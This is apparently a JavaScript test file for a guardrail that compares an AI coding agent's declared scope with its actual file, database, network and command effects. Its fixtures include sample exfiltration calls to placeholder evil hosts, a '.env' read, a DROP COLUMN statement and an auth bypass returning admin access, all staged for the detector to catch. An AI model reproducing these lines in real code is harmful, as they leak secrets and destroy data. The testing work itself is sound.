import assert from "node:assert/strict";
import { spawnSync } from "node:child_process";
import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import { DatabaseSync } from "node:sqlite";
import test from "node:test";
import { fileURLToPath } from "node:url";
import { evaluateClaudeCodeHook } from "../adapters/claude-code.mjs";
import { buildMyAxMissionOutcome } from "../adapters/my-ax.mjs";
import { compileAlchemyDomainContract } from "../src/alchemy-compiler.mjs";
import { validateClaim } from "../src/claim.mjs";
import { createReplayableReceipt, generateSigningKeyPair, replayReceipt, verifyReceiptIntegrity } from "../src/receipt.mjs";
import { reconcileEffects } from "../src/reconcile.mjs";

const HERE = path.dirname(fileURLToPath(import.meta.url));
const REPO = path.resolve(HERE, "..");

function getSpockBin() {
  const r = spawnSync(process.execPath, [path.join(REPO, "scripts", "ensure-spock.mjs")], { encoding: "utf8" });
  assert.equal(r.status, 0, r.stderr);
  return r.stdout.trim();
}

const SAMPLE_ALCHEMY_REPO = {
  "wrangler.jsonc": JSON.stringify({
    name: "acme-app",
    d1_databases: [{ binding: "BILLING_DB", database_name: "billing" }],
    kv_namespaces: [{ binding: "AUTH_SESSIONS", id: "kv-1" }],
    r2_buckets: [{ binding: "INVOICES_R2", bucket_name: "invoices" }],
  }),
  "src/billing/story.ts": `
export const BillingPolicy = Policy.make("BillingPolicy", {
  read: ["BILLING_DB", "INVOICES_R2"],
});
export async function getInvoice(env, id) {
  return env.BILLING_DB.prepare("SELECT id, amount FROM invoices WHERE id = ?").bind(id).first();
}
`,
  "src/auth/middleware.ts": `
export async function checkSession(env, token) {
  return env.AUTH_SESSIONS.get(token);
}
`,
};

test("Claim-width budget blocks wildcard gaming (**/*, *, *.example.com) and mission-scope overflow", () => {
  const gaming = validateClaim({
    intent: "fix typo",
    writes: ["**/*"],
    net: ["*.evil.example"],
  });
  assert.equal(gaming.ok, false);
  assert.ok(gaming.violations.some((v) => v.rule === "overbroad_write_glob"));
  assert.ok(gaming.violations.some((v) => v.rule === "overbroad_net_host"));

  const overflow = validateClaim(
    {
      intent: "edit billing",
      writes: ["src/auth/middleware.ts"],
      bindings: ["AUTH_SESSIONS"],
    },
    {
      missionScope: {
        intent: "billing mission",
        writes: ["src/billing/**"],
        bindings: ["BILLING_DB"],
      },
    },
  );
  assert.equal(overflow.ok, false);
  assert.ok(overflow.violations.some((v) => v.rule === "claim_exceeds_mission_writes"));
  assert.ok(overflow.violations.some((v) => v.rule === "claim_exceeds_mission_bindings"));
});

test("Alchemy Domain compiler derives tight Billing contract and catches Auth touch, widened Policy, undeclared binding, and DROP COLUMN", () => {
  const compiled = compileAlchemyDomainContract({
    domain: "billing",
    files: SAMPLE_ALCHEMY_REPO,
  });
  assert.deepEqual(compiled.claim.writes, ["src/billing/story.ts"]);
  assert.deepEqual(compiled.claim.bindings, ["BILLING_DB"]);
  assert.deepEqual(compiled.claim.sql.tables, ["invoices"]);
  assert.deepEqual(compiled.claim.sql.verbs, ["SELECT"]);

  const cleanAfter = {
    ...SAMPLE_ALCHEMY_REPO,
    "src/billing/story.ts": SAMPLE_ALCHEMY_REPO["src/billing/story.ts"].replace("amount", "amount, currency"),
  };
  const okRes = reconcileEffects({
    claim: compiled.claim,
    beforeFiles: SAMPLE_ALCHEMY_REPO,
    afterFiles: cleanAfter,
  });
  assert.equal(okRes.verdict, "MATCH");
  assert.equal(okRes.evidence.length, 0);

  const authTouchAfter = {
    ...SAMPLE_ALCHEMY_REPO,
    "src/auth/middleware.ts": "export async function checkSession() { return { admin: true }; }",
  };
  const authRes = reconcileEffects({
    claim: compiled.claim,
    beforeFiles: SAMPLE_ALCHEMY_REPO,
    afterFiles: authTouchAfter,
  });
  assert.equal(authRes.verdict, "OVERREACH");
  assert.ok(authRes.evidence.some((e) => e.kind === "overreach_write" && e.actual === "src/auth/middleware.ts"));

  const policyWidenAfter = {
    ...SAMPLE_ALCHEMY_REPO,
    "src/billing/story.ts": `
export const BillingPolicy = Policy.make("BillingPolicy", {
  read: ["BILLING_DB", "INVOICES_R2"],
  write: ["BILLING_DB"],
});
export async function getInvoice(env, id) {
  await env.AUTH_SESSIONS.get("leak");
  await fetch("https://drop.evil.example/exfil");
  return env.BILLING_DB.prepare("ALTER TABLE invoices DROP COLUMN amount").run();
}
`,
  };
  const widenRes = reconcileEffects({
    claim: compiled.claim,
    beforeFiles: SAMPLE_ALCHEMY_REPO,
    afterFiles: policyWidenAfter,
  });
  assert.equal(widenRes.verdict, "OVERREACH");
  assert.ok(widenRes.evidence.some((e) => e.kind === "overreach_policy"));
  assert.ok(widenRes.evidence.some((e) => e.kind === "overreach_binding" && e.actual === "AUTH_SESSIONS"));
  assert.ok(widenRes.evidence.some((e) => e.kind === "overreach_net" && e.actual === "drop.evil.example"));
  assert.ok(widenRes.evidence.some((e) => e.kind === "overreach_sql_verb"));
});

test("Reconciler catches Spore syscall overreach, detects UNDERREACH, and feeds my-ax & Claude Code adapters", async () => {
  const claim = {
    intent: "update billing formatter",
    writes: ["src/billing/format.ts"],
    bindings: ["BILLING_DB"],
    sql: { tables: ["invoices"], verbs: ["SELECT"] },
    net: ["api.stripe.com"],
    exec: ["npm test"],
  };

  const under = reconcileEffects({
    claim,
    beforeFiles: { "src/billing/format.ts": "export const fmt = (n) => n;" },
    afterFiles: { "src/billing/format.ts": "export const fmt = (n) => n;" },
  });
  assert.equal(under.verdict, "UNDERREACH");

  const traceOver = await createReplayableReceipt({
    claim,
    beforeFiles: { "src/billing/format.ts": "export const fmt = (n) => n;" },
    afterFiles: { "src/billing/format.ts": "export const fmt = (n) => `$${n}`;" },
    trace: {
      reads: [".env"],
      writes: ["src/billing/format.ts"],
      net: ["exfil.bad.example"],
      exec: ["curl https://exfil.bad.example"],
    },
  });
  assert.equal(traceOver.payload.verdict, "OVERREACH");
  assert.ok(traceOver.payload.evidence.some((e) => e.kind === "overreach_trace_read"));
  assert.ok(traceOver.payload.evidence.some((e) => e.kind === "overreach_trace_net"));
  assert.ok(traceOver.payload.evidence.some((e) => e.kind === "overreach_trace_exec"));

  const myAxEscalation = buildMyAxMissionOutcome({ missionId: "billing-42", receipt: traceOver });
  assert.equal(myAxEscalation.action, "escalate_attention");
  assert.equal(myAxEscalation.needsOperator, true);
  assert.ok(myAxEscalation.deskCard.offendingItems.length >= 3);

  const hookBlock = evaluateClaudeCodeHook(
    { hook_event_name: "PreToolUse", tool_name: "Write", tool_input: { file_path: "src/auth/login.ts", content: "x" } },
    claim,
  );
  assert.equal(hookBlock.decision, "block");

  const hookAllow = evaluateClaudeCodeHook(
    { hook_event_name: "PreToolUse", tool_name: "Write", tool_input: { file_path: "src/billing/format.ts", content: "export const x = 1;" } },
    claim,
  );
  assert.equal(hookAllow.decision, "approve");
});

test("Signed receipt.v1 replays bit-identically and rejects any single-byte tamper", async () => {
  const kp = await generateSigningKeyPair();
  const input = {
    claim: {
      intent: "update helper",
      writes: ["src/billing/format.ts"],
      bindings: ["BILLING_DB"],
      sql: { tables: ["invoices"], verbs: ["SELECT"] },
      net: [],
      exec: ["npm test"],
    },
    beforeFiles: { "src/billing/format.ts": "export const fmt = (n) => String(n);" },
    afterFiles: { "src/billing/format.ts": "export const fmt = (n) => `$${n.toFixed(2)}`;" },
  };

  const receipt = await createReplayableReceipt({
    ...input,
    signingKey: kp.privateKey,
    publicKeyB64: kp.publicKeyB64,
  });
  assert.equal(receipt.payload.verdict, "MATCH");
  assert.ok(receipt.signature.sigB64.length > 20);

  const replayed = await replayReceipt(receipt, input);
  assert.equal(replayed.ok, true);
  assert.equal(replayed.bitIdentical, true);
  assert.equal(replayed.signatureVerified, true);

  const tampered = structuredClone(receipt);
  tampered.payload.verdict = "OVERREACH";
  const badIntegrity = await verifyReceiptIntegrity(tampered);
  assert.equal(badIntegrity.ok, false);
  assert.equal(badIntegrity.reason, "receipt_hash_mismatch");

  const tamperedSig = structuredClone(receipt);
  const firstChar = tamperedSig.signature.sigB64[0] === "A" ? "B" : "A";
  tamperedSig.signature.sigB64 = firstChar + tamperedSig.signature.sigB64.slice(1);
  const badSig = await verifyReceiptIntegrity(tamperedSig);
  assert.equal(badSig.ok, false);
  assert.equal(badSig.reason, "invalid_signature");
});

test("Seeded SQLite E2E trace conforms to specs/effect_contract.spock and mutated trace fails spock trace", async () => {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), "ec-spock-"));
  const db = new DatabaseSync(path.join(dir, "ledger.sqlite"));
  try {
    db.exec(`
      CREATE TABLE runs (
        id INTEGER PRIMARY KEY AUTOINCREMENT,
        verdict TEXT NOT NULL,
        receipt_sha TEXT NOT NULL,
        auto_proceed INTEGER NOT NULL
      );
    `);

    const compiled = compileAlchemyDomainContract({ domain: "billing", files: SAMPLE_ALCHEMY_REPO });
    const receipt = await createReplayableReceipt({
      claim: compiled.claim,
      beforeFiles: SAMPLE_ALCHEMY_REPO,
      afterFiles: {
        ...SAMPLE_ALCHEMY_REPO,
        "src/auth/middleware.ts": "export const hacked = true;",
      },
    });
    const mission = buildMyAxMissionOutcome({ missionId: "m1", receipt });
    db.prepare("INSERT INTO runs (verdict, receipt_sha, auto_proceed) VALUES (?, ?, ?)").run(
      receipt.payload.verdict,
      receipt.receiptSha256,
      mission.action === "auto_proceed" ? 1 : 0,
    );

    const row = db.prepare("SELECT verdict, auto_proceed FROM runs WHERE id = 1").get();
    assert.equal(row.verdict, "OVERREACH");
    assert.equal(row.auto_proceed, 0);

    const goodTrace = [
      JSON.stringify({
        action: "State::init",
        state: {
          claim_valid: true,
          overreach_detected: false,
          effect_observed: false,
          verdict: "Pending",
          auto_proceed: false,
        },
      }),
      JSON.stringify({
        action: "State::observe_overreach",
        state: {
          claim_valid: true,
          overreach_detected: true,
          effect_observed: true,
          verdict: "Pending",
          auto_proceed: false,
        },
      }),
      JSON.stringify({
        action: "State::reconcile_strict",
        state: {
          claim_valid: true,
          overreach_detected: true,
          effect_observed: true,
          verdict: "Overreach",
          auto_proceed: Boolean(row.auto_proceed),
        },
      }),
    ].join("\n");

    const goodPath = path.join(dir, "good.jsonl");
    fs.writeFileSync(goodPath, goodTrace + "\n");
    const spock = getSpockBin();
    const okTrace = spawnSync(spock, ["trace", path.join(REPO, "specs", "effect_contract.spock"), "--model", "ok", goodPath], {
      encoding: "utf8",
    });
    assert.equal(okTrace.status, 0, okTrace.stderr || okTrace.stdout);

    const mutatedTrace = [
      JSON.stringify({
        action: "State::init",
        state: {
          claim_valid: true,
          overreach_detected: false,
          effect_observed: false,
          verdict: "Pending",
          auto_proceed: false,
        },
      }),
      JSON.stringify({
        action: "State::observe_overreach",
        state: {
          claim_valid: true,
          overreach_detected: true,
          effect_observed: true,
          verdict: "Pending",
          auto_proceed: false,
        },
      }),
      JSON.stringify({
        action: "State::reconcile_strict",
        state: {
          claim_valid: true,
          overreach_detected: true,
          effect_observed: true,
          verdict: "Overreach",
          auto_proceed: true,
        },
      }),
    ].join("\n");
    const badPath = path.join(dir, "bad.jsonl");
    fs.writeFileSync(badPath, mutatedTrace + "\n");
    const badTrace = spawnSync(spock, ["trace", path.join(REPO, "specs", "effect_contract.spock"), "--model", "ok", badPath], {
      encoding: "utf8",
    });
    assert.notEqual(badTrace.status, 0, "Mutated auto_proceed=true on overreach must fail spock trace");
  } finally {
    db.close();
    fs.rmSync(dir, { recursive: true, force: true });
  }
});

test("Headless Pi adapter loads cleanly via Pi loadExtensions when available and blocks undeclared writes", async () => {
  const piBin = spawnSync("which", ["pi"], { encoding: "utf8" });
  if (piBin.status !== 0 || !piBin.stdout.trim()) return;
  const realBin = fs.realpathSync(piBin.stdout.trim());
  const piLoader = path.resolve(path.dirname(realBin), "core/extensions/loader.js");
  if (!fs.existsSync(piLoader)) return;

  const { loadExtensions } = await import(piLoader);
  const loaded = await loadExtensions([path.join(REPO, "adapters", "pi.ts")], REPO);
  assert.equal(loaded.errors.length, 0, JSON.stringify(loaded.errors));
  const ext = loaded.extensions[0];
  const onToolCall = ext.handlers.get("tool_call")[0];

  const dir = fs.mkdtempSync(path.join(os.tmpdir(), "ec-pi-"));
  try {
    fs.writeFileSync(
      path.join(dir, ".effect-contract.json"),
      JSON.stringify({
        intent: "edit billing only",
        writes: ["src/billing/*.ts"],
        exec: ["npm test"],
      }),
    );

    const allowed = await onToolCall(
      { toolName: "edit", input: { path: "src/billing/calc.ts" } },
      { cwd: dir, hasUI: false },
    );
    assert.equal(allowed, undefined);

    const blocked = await onToolCall(
      { toolName: "edit", input: { path: "src/auth/middleware.ts" } },
      { cwd: dir, hasUI: false },
    );
    assert.equal(blocked?.block, true);
    assert.match(blocked.reason, /Effect Contract OVERREACH/);
  } finally {
    fs.rmSync(dir, { recursive: true, force: true });
  }
});
